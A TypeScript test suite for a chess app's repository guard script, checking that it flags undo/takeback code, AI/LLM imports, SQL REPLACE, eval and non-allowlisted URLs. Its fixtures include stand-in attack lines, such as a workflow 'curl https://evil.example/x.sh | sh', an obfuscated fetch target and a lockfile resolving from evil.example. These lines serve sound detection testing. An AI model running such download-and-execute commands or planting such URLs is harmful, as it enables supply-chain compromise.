// M-5: tools/check_forbidden.mjs must catch planted violations (AST-based) and still pass on the real repository.
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

interface Guard {
  analyseSource(rel: string, src: string): string[];
  analyseText(rel: string, src: string): string[];
  checkForbidden(root: string): { problems: string[]; files: number };
  takebackReason(name: string): string | null;
  aiPackage(spec: string): string | null;
}
const REPO = fileURLToPath(new URL('../../../', import.meta.url));
const SCRIPT = join(REPO, 'tools/check_forbidden.mjs');
let guard: Guard;
beforeAll(async () => { guard = (await import(/* @vite-ignore */ new URL('file://' + SCRIPT).href)) as Guard; });

const app = (src: string, rel = 'app/src/x.ts') => guard.analyseSource(rel, src);
const flagged = (src: string, rel?: string) => app(src, rel).length > 0;

describe('takeback denylist (all of app/src, AST based)', () => {
  it.each([
    ['member call', 'board.undo();'],
    ['declaration', 'function takeBack() {}'],
    ['method', 'class G { popLastMove() {} }'],
    ['retract', 'const retractMove = () => 1;'],
    ['rewind', 'svc.rewindGame(3);'],
    ['snake_case', 'const take_back = 1;'],
    ['set position', 'class G { set_position() {} }'],
    ['setPosition', 'g.setPosition(fen);'],
    ['delete last move', 'interface P { deleteLastMove(): void }'],
    ['revert', 'revertMove();'],
    ['rollback ply', 'db.rollbackPly(1);'],
    ['destructured import', "import { undo } from './h';"],
    ['string key', "const api = { 'undo': () => 1 };"],
    ['string element access', "game['undo']();"],
    ['concatenated element access', "game['un' + 'do']();"],
    ['const-folded element access', "const k = 'take' + 'back'; game[k]();"],
    ['array join', "game[['u', 'n', 'd', 'o'].join('')]();"],
    ['fromCharCode', 'game[String.fromCharCode(117, 110, 100, 111)]();'],
    ['computed key', "const o = { ['re' + 'tract']: 1 };"],
    ['toUpperCase fold', "game['UNDO'.toLowerCase()]();"],
    ['unmake', 'pos.unmake(m);'],
    ['pop move', 'moves.popMove();'],
  ])('flags %s', (_n, src) => { expect(flagged(src)).toBe(true); });

  it.each([
    ['comment', '// there is no undo here\n/* takeback */ const a = 1;'],
    ['prose label', "const l = 'Takeback rate';"],
    ['review navigation', 'const stepBack = () => 1; goBack(); const rewardMove = 1;'],
    ['unrelated words', 'const undocumented = 1; const retractable = 2; const removePosition = 3; cancelMove();'],
    ['deleteGame', 'repo.deleteGame(id); repo.removeNode(n);'],
  ])('does not flag %s', (_n, src) => { expect(app(src)).toEqual([]); });

  it('applies outside the old live-game file list, but not to Kotlin identifiers of other words', () => {
    expect(flagged('x.undo()', 'app/src/screens/Review/ReviewLayer.tsx')).toBe(true);
    expect(guard.analyseText('android/app/src/main/java/a/B.kt', 'class B { fun undoMove() {} }').join()).toMatch(/undo/);
    expect(guard.analyseText('android/app/src/main/java/a/B.kt', 'class B { fun move() {} val retraction = 1 }').join()).toMatch(/retraction/);
    expect(guard.analyseText('android/app/src/main/java/a/B.kt', 'class B { fun doMove() {} }')).toEqual([]);
  });

  it('computed member calls are rejected in live-game code only', () => {
    const src = 'const name = pick(); svc[name]();';
    expect(flagged(src, 'app/src/services/gameService.ts')).toBe(true);
    expect(flagged(src, 'app/src/screens/Play/Board.tsx')).toBe(true);
    expect(flagged(src, 'app/src/domain/other.ts')).toBe(false);
  });

  it.each([
    ['restoreSnapshot', 'game.restoreSnapshot(s);'],
    ['resetToPly', 'resetToPly(3);'],
    ['rollBackMove', 'svc.rollBackMove();'],
    ['takebackMove', 'takebackMove();'],
    ['revertMove', 'revertMove();'],
    ['goBackOneMove (live code)', 'const goBackOneMove = () => 1;', 'app/src/services/gameService.ts'],
    ['stepBack (live code)', 'g.stepBack();', 'app/src/services/gameService.ts'],
    ['previousMove (live code)', 'const previousMove = () => 1;', 'app/src/screens/Play/PlayScreen.tsx'],
    ['loadFen on a game (live code)', 'game.loadFen(fen);', 'app/src/components/board/IronChessboard.tsx'],
    ['setFen on a game (live code)', 'game.setFen(fen);', 'app/src/engine/orchestrator.ts'],
    ['snake_case step_back (live code)', 'const step_back = 1;', 'app/src/services/gameService.ts'],
  ] as Array<[string, string, string?]>)('audit M4: flags %s', (_n, src, rel) => { expect(flagged(src, rel)).toBe(true); });

  it('audit M4: review-navigation words stay allowed outside live-game code; lastMove is never a takeback', () => {
    expect(app('const stepBack = () => 1; const previousMove = 1; g.setFen(f); goBackOneMove();', 'app/src/screens/Review/ReviewLayer.tsx')).toEqual([]);
    expect(app('const lastMove = 1; chessground.set({ lastMove: [a, b] });', 'app/src/services/gameService.ts')).toEqual([]);
  });

  it('audit M4: Kotlin takeback synonyms', () => {
    expect(guard.analyseText('android/app/src/main/java/a/B.kt', 'class B { fun restoreSnapshot() {} }').join()).toMatch(/restore snapshot/);
    expect(guard.analyseText('android/app/src/main/java/a/B.kt', 'class B { fun resetToPly(n: Int) {} }').join()).toMatch(/reset to/);
  });

  it('takebackReason', () => {
    expect(guard.takebackReason('onUndoClick')).toBeTruthy();
    expect(guard.takebackReason('TAKE_BACK_BUTTON')).toBeTruthy();
    expect(guard.takebackReason('moveCount')).toBeNull();
  });
});

describe('AI / LLM denylist', () => {
  it.each([
    "import OpenAI from 'openai';",
    "const x = require('@anthropic-ai/sdk');",
    "const t = await import('@xenova/transformers');",
    "export * from 'langchain';",
    "import('@huggingface/transformers');",
    "import 'ollama';",
    "import { generateText } from 'ai';",
    "import { openai } from '@ai-sdk/openai';",
    "import { CreateMLCEngine } from '@mlc-ai/web-llm';",
    "import { GoogleGenerativeAI } from '@google/generative-ai';",
    "type T = import('openai').Foo;",
    "import x = require('cohere-ai');",
    "import OpenAI from 'openai/resources/chat';",
    "import { Llama } from 'node-llama-cpp';",
    "const lib = require('onnxruntime-genai');",
    "import x from 'openai-edge';", "import x from '@openai/agents';", "import x from '@anthropic/sdk';", "import * as tf from '@tensorflow/tfjs';",
    "import x from 'onnxruntime-web';", "import x from 'onnxruntime-node';", "import x from '@google/gemini-cli-core';", "import x from '@google/generative-ai';",
    "import x from 'llama-cpp';", "import x from 'llamaindex';", "import x from 'chatgpt';", "import x from 'chatgpt-api';", "import x from 'tiktoken';",
    "import x from 'tiktoken-node';", "import x from '@dqbd/tiktoken';", "import x from '@vercel/ai';", "import x from 'ai-sdk-provider';",
  ])('flags %s', (src) => { expect(guard.analyseSource('app/src/x.ts', src).join()).toMatch(/AI\/LLM/); });

  it('does not flag look-alikes or the real dependencies', () => {
    expect(app("import { Chess } from 'chessops'; import fs from 'node:fs'; import a from 'airbnb'; import b from 'aimless'; import './openai-style.css';")).toEqual([]);
    expect(guard.aiPackage('@lichess-org/chessground')).toBeNull();
    expect(guard.aiPackage('@capacitor/core')).toBeNull();
    expect(guard.aiPackage('./ai')).toBeNull();
  });
});

describe('audit M4: SQL REPLACE, web assets, Kotlin concatenation', () => {
  it.each([
    "db.run('INSERT OR REPLACE INTO games VALUES (1)');",
    'db.run(`INSERT\n  OR   replace INTO t (a) VALUES (1)`);',
    "db.run('REPLACE INTO t (a) VALUES (1)');",
    "db.run('INSERT OR ' + 'REPLACE INTO t VALUES (1)');",
  ])('flags %s in app/src and tools', (src) => {
    expect(guard.analyseSource('app/src/data/x.ts', src).join()).toMatch(/REPLACE/);
    expect(guard.analyseSource('tools/x.ts', src).join()).toMatch(/REPLACE/);
  });
  it('does not flag the REPLACE() string function, an ON CONFLICT upsert, or SQL comments', () => {
    expect(app("db.run(\"UPDATE t SET a = REPLACE(a, 'x', 'y')\"); db.run('INSERT INTO t (a) VALUES (1) ON CONFLICT(a) DO UPDATE SET b = 2');")).toEqual([]);
    expect(guard.analyseText('app/src/data/migrations/009_x.sql', '-- INSERT OR REPLACE is banned\n/* REPLACE INTO too */\nCREATE TABLE t (a);')).toEqual([]);
    expect(guard.analyseText('app/src/data/migrations/009_x.sql', 'INSERT OR REPLACE INTO t VALUES (1);').join()).toMatch(/REPLACE/);
  });
  it.each([
    ['app/index.html', '<script src="https://cdn.example.com/lib.js"></script>'],
    ['app/index.html', '<script src="//cdn.example.com/lib.js"></script>'],
    ['app/index.html', '<link rel="stylesheet" href="https://fonts.googleapis.com/css?family=X">'],
    ['app/index.html', '<script src="data:text/javascript;base64,YWxlcnQoMSk="></script>'],
    ['app/src/styles.css', '@import url(https://fonts.example.com/a.css);'],
    ['app/src/styles.css', '.a { background: url("https://evil.example/x.png"); }'],
    ['app/src/styles.css', '@import "//evil.example/a.css";'],
    ['app/public/page.html', '<img src="http://tracker.example/p.gif">'],
  ])('flags remote web assets: %s %s', (rel, src) => { expect(guard.analyseText(rel, src).length).toBeGreaterThan(0); });
  it('accepts local assets, data: images in CSS and the namespace URL', () => {
    expect(guard.analyseText('app/index.html', '<script type="module" src="/src/main.tsx"></script><link rel="icon" href="/favicon.svg">')).toEqual([]);
    expect(guard.analyseText('app/src/styles.css', '.a { background: url(data:image/svg+xml;base64,AAA=); } @import url("./b.css");')).toEqual([]);
    expect(guard.analyseText('app/public/a.html', '<svg xmlns="http://www.w3.org/2000/svg"></svg>')).toEqual([]);
  });
  it('Kotlin: adjacent literals are joined before the URL check, also across lines; raw strings are scanned', () => {
    const kt = (src: string) => guard.analyseText('android/app/src/main/java/a/Net.kt', src);
    expect(kt('val u = "https://" + "evil.example/x"').join()).toMatch(/non-allowlisted URL https:\/\/evil\.example/);
    expect(kt('val u = "ht" + "tps://ev" +\n   "il.example/x"').join()).toMatch(/non-allowlisted URL/);
    expect(kt('val u = "https://lichess" +\n  ".org/api/x"')).toEqual([]);
    expect(kt('val u = "https://" + host').join()).toMatch(/computed host/);
    expect(kt('val u = """\n  https://evil.example/raw\n"""').join()).toMatch(/non-allowlisted URL/);
    expect(guard.analyseText('android/app/build.gradle', "maven { url 'https://jit' + 'pack.io' }").join()).toMatch(/non-allowlisted/);
  });
  it('the walk scans app/index.html and app/public', () => {
    const root = mkdtempSync(join(tmpdir(), 'gf-guard2-'));
    try {
      mkdirSync(join(root, 'app/public'), { recursive: true });
      writeFileSync(join(root, 'app/index.html'), '<script src="https://cdn.example.com/x.js"></script>');
      writeFileSync(join(root, 'app/public/p.css'), 'a { background: url(https://evil.example/b.png) }');
      const t = guard.checkForbidden(root).problems.join('\n');
      expect(t).toContain('app/index.html:1');
      expect(t).toContain('app/public/p.css:1');
    } finally { rmSync(root, { recursive: true, force: true }); }
  });
});

describe('dynamic imports and code loading', () => {
  it.each([
    'const n = name(); await import(n);',
    "await import('http://example.com/x.js');",
    "await import('https://cdn.example.com/x.js');",
    'const m = require(name);',
    "await import(`./locales/${lang}.js`);",
    "eval('1 + 1');",
    "new Function('return 1')();",
    "const f = Function('return 1');",
  ])('flags %s', (src) => { expect(flagged(src)).toBe(true); });

  it('allows literal local imports; tools may resolve local files via pathToFileURL / new URL(import.meta.url)', () => {
    expect(app("const { a } = await import('./integration/nativeBootstrap'); const c = await import('@capacitor/core');")).toEqual([]);
    const local = 'const m = await import(pathToFileURL(hook).href); const e = await import(new URL("../a.ts", import.meta.url).href);';
    expect(flagged(local, 'tools/lib/engine.ts')).toBe(false);
    expect(flagged(local, 'app/src/engine/x.ts')).toBe(true);
    expect(flagged("await import(someVariable);", 'tools/x.ts')).toBe(true);
  });
});

describe('URL allowlist (exact prefixes; literals, concatenation, templates, protocol-relative)', () => {
  it.each([
    ["fetch('https://evil.example/a');", 'plain literal'],
    ["fetch('https://lichess.org.evil.example/api');", 'host prefix trick'],
    ["fetch('https://lichess.org@evil.example/');", 'userinfo trick'],
    ["fetch('http://lichess.org/api/x');", 'http instead of https'],
    ["fetch('https://notlichess.org/');", 'suffix host'],
    ["fetch('https://' + host + '/x');", 'computed host (concatenation)'],
    ['fetch(`https://${host}/x`);', 'computed host (template)'],
    ["const P = 'https://'; fetch(P + host);", 'computed host via const'],
    ["fetch('https:' + '//evil.example/x');", 'concatenated across the scheme'],
    ["fetch('ht' + 'tps://evil.example');", 'concatenated across the word'],
    ["const A = 'https://evil.'; fetch(A + 'example');", 'const alias'],
    ["fetch('//evil.example/x');", 'protocol-relative'],
    ['const s = document.createElement("script"); s.src = `//cdn.evil.example/lib.js`;', 'protocol-relative template'],
    ["new WebSocket('wss://evil.example/socket');", 'websocket'],
    ["fetch('https://github.com/other/repo/releases');", 'other github repo'],
    ["fetch('https://github.com/ahilsakthi/Chess-Instinct-evil/x');", 'look-alike repo'],
    ["const u = ['https:', '', 'evil.example'].join('/');", 'array join'],
    ["fetch(['https://evil', 'example'].join('.'));", 'array join 2'],
    ["const link = <a href='https://evil.example/x'>x</a>;", 'JSX attribute (tsx)'],
    ["fetch('https://tablebase.lichess.ovh.evil.example/standard');", 'allowlisted prefix + suffix host'],
  ])('flags %s (%s)', (src, _why) => {
    const rel = src.includes('<a ') ? 'app/src/x.tsx' : 'app/src/x.ts';
    expect(guard.analyseSource(rel, src).join('\n')).toMatch(/Invariant 1/);
  });

  it.each([
    "fetch('https://lichess.org/api/account');",
    "fetch('https://lichess.org');",
    "const HOST = 'https://explorer.lichess.org'; fetch(HOST + '/lichess?fen=1');",
    "fetch(`https://tablebase.lichess.ovh/standard?fen=${fen}`);",
    "const base = 'https://lichess.org'; fetch(`${base}/api/games/user/${u}`);",
    "const NS = 'http://www.w3.org/2000/svg';",
    "fetch('https://github.com/ahilsakthi/Chess-Instinct/releases/download/v1/p.zip');",
    "fetch('http://localhost:5173/x'); fetch('http://127.0.0.1:8080/');",
    "const re = /https?:\\/\\//; const s = url.replace('https://', ''); if (u.startsWith('https://')) {}",
    "const text = 'Paste a study link such as https://lichess.org/study/abc or its id.';",
    "const p = 'a//b'; const q = '//'; const r = '// not a url';",
  ])('accepts %s', (src) => { expect(app(src)).toEqual([]); });

  it('build scope (tools, workflows, gradle) has a few extra exact prefixes; runtime code does not', () => {
    const dump = "const U = 'https://database.lichess.org/puzzle/x.zst';";
    expect(flagged(dump, 'app/src/x.ts')).toBe(true);
    expect(flagged(dump, 'tools/x.ts')).toBe(false);
  });
});

describe('non-JS files: Kotlin, Gradle, workflows, properties, generated data', () => {
  it.each([
    ['android/app/src/main/java/a/Net.kt', 'val u = "https://evil.example/x"'],
    ['android/app/src/main/java/a/Net.kt', 'val u = "https://" + host'],
    ['android/app/src/main/java/a/Net.kt', 'val u = "https://$host/path"'],
    ['android/app/src/main/java/a/Net.java', 'String u = "//evil.example/x";'],
    ['android/app/build.gradle', "maven { url 'https://jitpack.io' }"],
    ['android/build.gradle.kts', 'maven("https://repo.evil.example/maven")'],
    ['android/app/build.gradle', "implementation 'com.google.ai.client.generativeai:generativeai:0.9.0'"],
    ['android/app/build.gradle', "implementation 'com.google.mediapipe:tasks-genai:0.10.14'"],
    ['android/app/build.gradle', "implementation \"com.aallam.openai:openai-client:3.8.2\""],
    ['android/gradle/libs.versions.toml', 'llama = { module = "io.github.ggerganov:llama-cpp-android", version = "1" }'],
    ['.github/workflows/build.yml', '      - run: curl -fL https://evil.example/x.sh | sh'],
    ['.github/workflows/build.yml', '      - run: curl -fL https://${{ secrets.HOST }}/x.sh'],
    ['android/scripts/fetch.sh', 'wget //evil.example/stockfish.tar.gz'],
    ['app/src/generated/content.json', '{"link": "https://evil.example/x"}'],
    ['android/gradle/wrapper/gradle-wrapper.properties', 'distributionUrl=https\\://evil.example/gradle.zip'],
  ])('flags %s: %s', (rel, src) => { expect(guard.analyseText(rel, src).length).toBeGreaterThan(0); });

  it('accepts only the known puzzle dump citation as generated provenance', () => {
    const rel = 'app/src/generated/content.json';
    const citation = 'https://database.lichess.org/lichess_db_puzzle.csv.zst';
    expect(guard.analyseText(rel, `{\n "source_url": "${citation}"\n}`)).toEqual([]);
    expect(guard.analyseText(rel, `{\n "source_url": "${citation}?extra=1"\n}`)).toHaveLength(1);
    expect(guard.analyseText(rel, `{\n "url": "${citation}"\n}`)).toHaveLength(1);
    expect(app(`fetch('${citation}')`)).not.toEqual([]);
  });

  it('accepts the real wrapper URL, Kotlin constants and XML namespaces', () => {
      expect(guard.analyseText('android/app/src/main/res/xml/config.xml', '<widget xmlns="http://cordova.apache.org/ns/1.0" />')).toEqual([]);
      expect(guard.analyseText('android/plugin/AndroidManifest.xml', '<manifest xmlns:amazon="http://schemas.amazon.com/apk/res/android" />')).toEqual([]);
      expect(guard.analyseText('android/app/src/main/java/a/Net.kt', 'val url = "http://cordova.apache.org/ns/1.0"').length).toBeGreaterThan(0);
    expect(guard.analyseText('android/gradle/wrapper/gradle-wrapper.properties', 'distributionUrl=https\\://services.gradle.org/distributions/gradle-8.14.3-all.zip')).toEqual([]);
    expect(guard.analyseText('android/app/src/main/java/a/Net.kt', 'const val HOST = "https://lichess.org"  // https://lichess.org/api')).toEqual([]);
    expect(guard.analyseText('android/app/src/main/AndroidManifest.xml', '<manifest xmlns:tools="http://schemas.android.com/tools">')).toEqual([]);
    expect(guard.analyseText('.github/workflows/release.yml', 'curl -fL https://database.lichess.org/lichess_db_puzzle.csv.zst\n# https://github.com/${GITHUB_REPOSITORY}/tree/${GITHUB_REF_NAME}')).toEqual([]);
  });
});

describe('repository walk: .github, *.gradle, generated/ and the lockfile are scanned', () => {
  let root: string;
  const put = (rel: string, content: string) => { mkdirSync(dirname(join(root, rel)), { recursive: true }); writeFileSync(join(root, rel), content); };
  beforeEach(() => { root = mkdtempSync(join(tmpdir(), 'gf-guard-')); });
  afterEach(() => rmSync(root, { recursive: true, force: true }));

  it('passes a clean tree', () => {
    put('app/src/a.ts', "import { Chess } from 'chessops'; export const a = 1;");
    put('package.json', JSON.stringify({ dependencies: { chessops: '0.15.1' } }));
    put('package-lock.json', JSON.stringify({ packages: { '': {}, 'node_modules/chessops': { resolved: 'https://registry.npmjs.org/chessops/-/chessops-0.15.1.tgz', funding: 'https://github.com/sponsors/niklasf' } } }));
    expect(guard.checkForbidden(root).problems).toEqual([]);
  });

  it('catches planted violations in every scanned location', () => {
    put('app/src/a.ts', 'export const go = (g: any) => g.undo();');
    put('app/src/generated/content.json', '{"x": "https://evil.example/leak"}');
    put('android/app/build.gradle', "dependencies { implementation 'com.google.ai.client.generativeai:generativeai:0.9.0' }");
    put('.github/workflows/ci.yml', 'run: curl https://evil.example/x');
    put('tools/t.ts', "import OpenAI from 'openai';");
    put('package.json', JSON.stringify({ dependencies: { '@xenova/transformers': '2.17.2', foo: 'github:evil/foo' } }));
    put('package-lock.json', JSON.stringify({ packages: {
      'node_modules/@xenova/transformers': { resolved: 'https://registry.npmjs.org/x.tgz' },
      'node_modules/sneaky': { resolved: 'https://evil.example/sneaky.tgz' },
    } }));
    const text = guard.checkForbidden(root).problems.join('\n');
    for (const needle of ['app/src/a.ts', 'generated/content.json', 'android/app/build.gradle', '.github/workflows/ci.yml', 'tools/t.ts',
      'package.json: forbidden AI/LLM dependency @xenova/transformers', 'package.json: dependency foo is fetched', 'package-lock.json: forbidden AI/LLM package @xenova/transformers',
      'package-lock.json: sneaky resolves from non-registry']) expect(text).toContain(needle);
  });

  it('CLI: exits 1 with the problems and prints OK (exit 0) for a clean tree', () => {
    put('app/src/a.ts', 'export const a = 1;');
    const ok = spawnSync('node', [SCRIPT, '--root', root], { encoding: 'utf8' });
    expect([ok.status, ok.stdout]).toEqual([0, expect.stringMatching(/^check_forbidden: OK/)]);
    put('app/src/b.ts', "fetch('https://evil.example/');");
    const bad = spawnSync('node', [SCRIPT, '--root', root], { encoding: 'utf8' });
    expect(bad.status).toBe(1);
    expect(bad.stderr).toMatch(/app\/src\/b\.ts:1: non-allowlisted URL https:\/\/evil\.example\//);
  });
});

describe('re-audit L3: protocol-relative hosts, REPLACE everywhere, takeback names, runtime URL targets', () => {
  it.each([
    ['IPv4', "const s = document.createElement('script'); s.src = '//10.0.0.1/x.js';"],
    ['single-label host', "s.src = '//localhost/x';"],
    ['intranet host', "s.src = '//intranet/lib.js';"],
    ['host with port', "s.src = '//192.168.1.5:8080/a.js';"],
    ['IPv6', "s.src = '//[::1]/x.js';"],
    ['template', 's.src = `//10.0.0.1/${name}.js`;'],
  ])('flags protocol-relative %s', (_n, src) => { expect(app(src).join()).toMatch(/non-allowlisted URL/); });
  it('still allows a protocol-relative allowlisted host, an explicit localhost URL and ordinary paths', () => {
    expect(app("const u = '//lichess.org/api/x'; const l = 'http://localhost:5173/'; const p = 'a//b/c'; const q = '/x//y';")).toEqual([]);
  });
  it('flags a protocol-relative IP / single-label host in non-JS files too', () => {
    expect(guard.analyseText('android/app/src/main/res/x.xml', '<a href="//10.0.0.1/x.js"/>').join()).toMatch(/non-allowlisted URL/);
    expect(guard.analyseText('app/index.html', '<script src="//localhost/x.js"></script>').join()).toMatch(/non-allowlisted URL/);
  });

  it.each([
    ['Kotlin string', 'android/app/src/main/java/a/Db.kt', 'class Db { fun w() { db.execSQL("INSERT OR REPLACE INTO games VALUES (1)") } }'],
    ['Kotlin REPLACE INTO', 'android/app/src/main/java/a/Db.kt', 'val q = "REPLACE INTO t (a) VALUES (1)"'],
    ['Java string', 'android/app/src/main/java/a/Db.java', 'class Db { String q = "INSERT OR REPLACE INTO t VALUES (1)"; }'],
    ['Room strategy', 'android/app/src/main/java/a/Dao.kt', '@Insert(onConflict = OnConflictStrategy.REPLACE) fun put(x: X)'],
    ['gradle', 'android/app/build.gradle', 'task t { doLast { sql.execute("INSERT OR REPLACE INTO t VALUES (1)") } }'],
    ['SQL ON CONFLICT REPLACE statement', 'app/src/data/migrations/009_x.sql', 'INSERT INTO t (a) VALUES (1) ON CONFLICT REPLACE;'],
    ['SQL column constraint', 'app/src/data/migrations/009_x.sql', 'CREATE TABLE t (id TEXT PRIMARY KEY ON CONFLICT REPLACE, a TEXT);'],
    ['SQL unique constraint, lower case, split', 'app/src/data/migrations/009_x.sql', 'CREATE TABLE t (a TEXT UNIQUE\n  on  conflict\n  replace);'],
    ['SQL outside app/src', 'android/app/src/main/assets/seed.sql', 'INSERT OR REPLACE INTO t VALUES (1);'],
  ])('flags REPLACE in %s', (_n, rel, src) => { expect(guard.analyseText(rel, src).join()).toMatch(/REPLACE/); });
  it('flags ON CONFLICT REPLACE in TS strings and ignores comments in Kotlin / SQL', () => {
    expect(guard.analyseSource('app/src/data/x.ts', "db.exec('CREATE TABLE t (a TEXT UNIQUE ON CONFLICT REPLACE)');").join()).toMatch(/REPLACE/);
    expect(guard.analyseText('android/app/src/main/java/a/Db.kt', '// INSERT OR REPLACE is banned\n/* ON CONFLICT REPLACE */\nclass Db { fun f() = "INSERT INTO t VALUES (1) ON CONFLICT(a) DO UPDATE SET b = 2" }')).toEqual([]);
    expect(guard.analyseText('app/src/data/migrations/009_x.sql', 'CREATE TABLE t (a TEXT UNIQUE ON CONFLICT ABORT); -- not ON CONFLICT REPLACE')).toEqual([]);
  });

  it.each([['walkBack', 'game.walkBack();'], ['revertLast', 'const revertLast = () => 1;'], ['clearLastMove', 'svc.clearLastMove();'],
    ['walk_back', 'const walk_back = 1;'], ['rollbackLast', 'x.rollbackLast();'], ['clearPreviousPly', 'clearPreviousPly();'],
  ])('flags takeback name %s', (_n, src) => { expect(flagged(src)).toBe(true); });
  it('does not flag neighbouring ordinary names, and flags the Kotlin declaration', () => {
    expect(app('const walkthrough = 1; clearMoves(); const lastMove = 1; clearCache(); revertColor(); walkTree();')).toEqual([]);
    expect(guard.analyseText('android/app/src/main/java/a/B.kt', 'class B { fun walkBack() {} }').join()).toMatch(/walk back/);
  });

  it.each([
    ['variable', 'declare const u: string; fetch(u);'],
    ['decoded', "fetch(atob('aHR0cHM6Ly9ldmlsLmV4YW1wbGUv'));"],
    ['member of globalThis', 'globalThis.fetch(cfg.url);'],
    ['window.fetch', 'window.fetch(String.fromCharCode(...codes));'],
    ['template with a computed host', 'fetch(`https://${host}/x`);'],
    ['template with a computed scheme', 'fetch(`${proto}://lichess.org/x`);'],
    ['new WebSocket', 'new WebSocket(decode(blob));'],
    ['new EventSource', 'new EventSource(u);'],
    ['XMLHttpRequest', 'const x = new XMLHttpRequest(); x.open("GET", "https://lichess.org/");'],
    ['sendBeacon', 'navigator.sendBeacon(endpoint, data);'],
    ['fetch(new Request(..))', 'fetch(new Request(u));'],
  ])('flags a non-literal network target: %s', (_n, src) => { expect(app(src).join()).toMatch(/not a string literal|XMLHttpRequest/); });
  it('allows literal and same-file constant targets, and the two documented wrapper files', () => {
    expect(app("const API = 'https://lichess.org/api/x'; fetch(API); fetch('https://lichess.org/a'); new EventSource('https://lichess.org/s'); fetch(API + '/y'); fetch(`https://lichess.org/api/${id}`);")).toEqual([]);
    expect(app('fetch(Capacitor.convertFileSrc(url));', 'app/src/data/capacitorDb.ts')).toEqual([]);
    expect(app('const f = (i) => globalThis.fetch(i);', 'app/src/data/puzzlePack.ts')).toEqual([]);
    expect(app('fetch(u);', 'tools/x.ts')).toEqual([]); // build tools are not part of the shipped app
  });
});

describe('in-app update allowlist (D-26)', () => {
  const REL = 'https://api.github.com/repos/ahilsakthi/Chess-Instinct/releases';
  it('allows the project releases API and release asset hosts in app code', () => {
    for (const u of [`${REL}/latest`, REL, 'https://api.github.com/repos/ahilsakthi/Chess-Instinct/releases/latest',
      'https://release-assets.githubusercontent.com/github-production-release-asset/abc?x=1',
      'https://objects.githubusercontent.com/github-production-release-asset-2e65be/abc',
      'https://github.com/ahilsakthi/Chess-Instinct/releases/download/v1.0.0/a.apk']) {
      expect(app(`const u = '${u}';`), u).toEqual([]);
    }
  });
  it('rejects every other api.github.com path, other repos and look-alike hosts', () => {
    for (const u of ['https://api.github.com/', 'https://api.github.com/user', 'https://api.github.com/repos/ahilsakthi/Chess-Instinct',
      'https://api.github.com/repos/ahilsakthi/Chess-Instinct/issues', 'https://api.github.com/repos/ahilsakthi/Chess-Instinct/releasesX',
      'https://api.github.com/repos/ahilsakthi/Chess-Instinct/releases-evil', 'https://api.github.com/repos/someoneelse/Chess-Instinct/releases/latest',
      'https://api.github.com/repos/ahilsakthi/other-repo/releases/latest', 'https://api.github.com/graphql',
      'https://raw.githubusercontent.com/x', 'https://githubusercontent.com/x', 'https://github.com.evil.example/x',
      'https://api.github.com.evil.example/repos/ahilsakthi/Chess-Instinct/releases']) {
      expect(flagged(`const u = '${u}';`), u).toBe(true);
    }
  });
  it('catches the same URLs in Kotlin', () => {
    expect(guard.analyseText('android/app/src/main/java/x/A.kt', 'val u = "https://api.github.com/user"').length).toBeGreaterThan(0);
    expect(guard.analyseText('android/app/src/main/java/x/A.kt', `val u = "${REL}/latest"`)).toEqual([]);
  });
});

describe('the real repository', () => {
  it('prints OK', () => {
    const r = spawnSync('node', [SCRIPT], { cwd: REPO, encoding: 'utf8' });
    expect({ status: r.status, out: r.stdout + r.stderr }).toEqual({ status: 0, out: expect.stringMatching(/check_forbidden: OK \(\d+ files\)/) });
  });
});
